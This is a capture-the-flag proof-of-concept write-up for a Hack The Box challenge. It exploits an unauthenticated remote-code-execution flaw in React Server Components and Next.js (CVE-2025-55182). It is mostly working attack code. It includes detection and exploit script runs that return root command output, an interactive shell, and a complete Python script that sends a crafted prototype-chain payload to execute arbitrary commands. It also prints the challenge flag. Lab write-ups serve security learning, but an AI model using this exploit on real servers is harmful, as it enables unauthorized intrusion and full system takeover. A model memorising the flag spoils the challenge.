# HTB ReactOOPS :  Proof of Concept

## Working Exploit

### Prerequisites
```bash
git clone https://github.com/freeqaz/react2shell.git
cd react2shell
chmod +x *.sh
```

### Complete Exploitation

#### Step 1: Detection
```bash
./detect.sh http://154.57.164.69:31265/
```
Expected output on vulnerable target:
```
[*] React2Shell Detection Probe (CVE-2025-55182 / CVE-2025-66478)
[*] Target: http://154.57.164.69:31265/

[*] HTTP Status: 500
[!] VULNERABLE - Server returned 500 with E{"digest" pattern

[*] Response body:
0:{"a":"$@1","f":"","b":"s8I48LfEDhqpCdFN5-HbU"}
1:E{"digest":"346246470"}

[!] This server is running a vulnerable version of React RSC / Next.js
```

#### Step 2: RCE Command Execution
```bash
./exploit-redirect.sh -q http://154.57.164.69:31265 "id"
# uid=0(root) gid=0(root) groups=0(root)

./exploit-redirect.sh -q http://154.57.164.69:31265 "ls /app"
# app  flag.txt  next-env.d.ts  next.config.mjs  node_modules  ...
```

#### Step 3: Flag Extraction
```bash
./exploit-redirect.sh -q http://154.57.164.69:31265 "cat /app/flag.txt"
# HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}
```

### Interactive Shell
```bash
./shell.sh http://154.57.164.69:31265
# Then inside the shell:
id
pwd
ls -la
cat /app/flag.txt
```

### Manual Raw HTTP Exploit

If you don't want to clone the react2shell repo, you can craft the exploit manually with Python:

```python
#!/usr/bin/env python3
"""
HTB ReactOOPS :  Manual React2Shell Exploit (CVE-2025-55182)
Sends a crafted multipart POST to traverse the prototype chain
and execute arbitrary commands on the Next.js server.
"""
import requests

def exploit(target, command):
    """Execute a command on the vulnerable Next.js server."""
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    
    # Payload that traverses to Function.prototype.constructor
    # and executes the command
    payload = f"""{{
  "then": "$1:__proto__:constructor:then",
  "status": "resolved_model",
  "value": "{command}",
  "_response": {{ "id": "1", "chunks": [] }}
}}"""
    
    # Build multipart body
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="1"\r\n\r\n'
        f"{payload}\r\n"
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="0"\r\n\r\n'
        '"$@1"\r\n'
        f"--{boundary}--\r\n"
    )
    
    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "Next-Action": "x",
        "Host": target.split("://")[1].split("/")[0],
    }
    
    url = target if not target.startswith("http") else target
    if not url.startswith("http"):
        url = f"http://{url}"
    
    print(f"[*] Sending exploit to {url}...")
    r = requests.post(url, data=body, headers=headers, timeout=10)
    print(f"[*] Response: {r.status_code}")
    print(r.text[:1000])
    return r.text


if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "http://154.57.164.69:31265"
    command = sys.argv[2] if len(sys.argv) > 2 else "cat /app/flag.txt"
    exploit(target, command)
```

### Verification Checklist

- [ ] `./detect.sh` returns HTTP 500 with `E{"digest"` pattern
- [ ] `./exploit-redirect.sh -q "id"` returns `uid=0(root)`
- [ ] `./exploit-redirect.sh -q "cat /app/flag.txt"` returns the flag
- [ ] Flag: `HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`

---

## Flag
`HTB{jus7_1n_c4s3_y0u_m1ss3d_r34ct2sh3ll___cr1t1c4l_un4uth3nt1c4t3d_RCE_1n_R34ct___CVE-2025-55182}`

---

## Troubleshooting

| Issue | Solution |
|-------|----------|
| Detection returns 200 | Target may be patched (Next.js 16.0.7+); check version |
| Exploit returns empty output | Ensure URL has trailing slash for `detect.sh` |
| `git clone` fails | Use HTTPS URL or check network access |
| `chmod: No such file` | Ensure you're in the cloned directory |
| `requests` not installed (manual Python) | `pip install requests` |
| Connection refused | Challenge instance may have expired :  restart from HTB web UI |
